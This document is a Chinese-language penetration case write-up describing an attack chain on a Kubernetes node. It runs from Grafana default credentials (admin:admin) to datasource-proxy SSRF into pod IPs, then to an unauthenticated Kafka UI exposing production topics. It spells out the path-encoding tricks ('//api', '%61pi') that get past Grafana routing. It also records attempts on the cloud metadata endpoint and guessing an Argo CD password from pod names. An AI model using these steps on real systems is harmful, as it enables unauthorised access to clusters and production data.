# 案例：Grafana super admin → 集群内 Pod IP → 生产 Kafka（2026-11）

目标形态：一台 k8s 节点，此前只挑过几个端口扫，判「没东西」。

## 重新发现

对节点 `-p-` 全扫，一次出 **21 个 NodePort**（30000-32767 段）。逐个指纹才看到：
Grafana / Prometheus / Argo CD / Kafka UI 及其背后的 Spring 应用、Jetty 应用全家。
**教训：k8s 节点必须整段扫，挑端口扫等于没扫。**

## 链路

```
Grafana 8.5.3  admin:admin            ← 默认口令，/api/user 回 isGrafanaAdmin:true
  ├ /api/admin/settings  → 密钥全遮罩，SQLite，无文件读
  ├ 数据源 proxy         → 集群内 SSRF，直达 Pod IP
  └ /api/user            → 判断 server admin 唯一可靠字段

Prometheus 2.54.1 零鉴权
  └ kube-state-metrics → kube_pod_info / kube_pod_container_info
     → 1395 容器 / 381 Pod IP / 8 节点池 / GCP project 名
```

拿到的集群内坐标（示例形态）：

```
kafka-ui        10.4.38.25:8080    无鉴权，/api/clusters 直出生产 Kafka
argocd-server   10.4.13.5:8080    口令已改（Pod 名当口令失败）
mariadb-0       10.4.13.10:3306
redis-cluster-0 10.4.28.3:6379
```

## 打 Kafka UI 的具体路径

```
GET /api/datasources/proxy/<id>/api/clusters
# 直接发会被 Grafana 路由吃掉，回 404 page not found（Go 风格）
GET /api/datasources/proxy/<id>//api/clusters        → 200 有效
GET /api/datasources/proxy/<id>/%61pi/clusters       → 200 有效

→ [{"name":"kafka","status":"online","brokerCount":3}]
GET /api/clusters/kafka/topics?page=1&perPage=100    → 全部 topic + 分区/副本/offset
```

`/actuator/health`、`/actuator/info`、`/actuator/prometheus` 开着，`env`/`heapdump`/`mappings` 全关。
`/api/info` 的 `enabledFeatures: []` = **动态配置未开**，加不了 cluster/connector，connector 型 RCE 走不通。

## 一并验证掉的两条死路

- **metadata**：从 Pod 内打 `169.254.169.254` 回来的是 Google 前端 `Error 403 (Forbidden)!!1` **网页**，
  不是 metadata 服务器的纯文本 403 ⇒ concealment 生效，`Metadata-Flavor` 加不加一样。改 header 值、改 DNS 名、
  换 infinity/prometheus 两种数据源类型全试过，一律同一张 Google 错误页。判死。
- **Argo CD**：`/api/v1/settings` 公开但无 dex/oidc；匿名访问关；Pod 名（从 kube-state-metrics 拿到
  `argocd-server-5f77977fb5-gxnjt`）当初始口令失败 ⇒ 已改口令。v3.3.6 高于 CVE-2024-31989 影响范围。
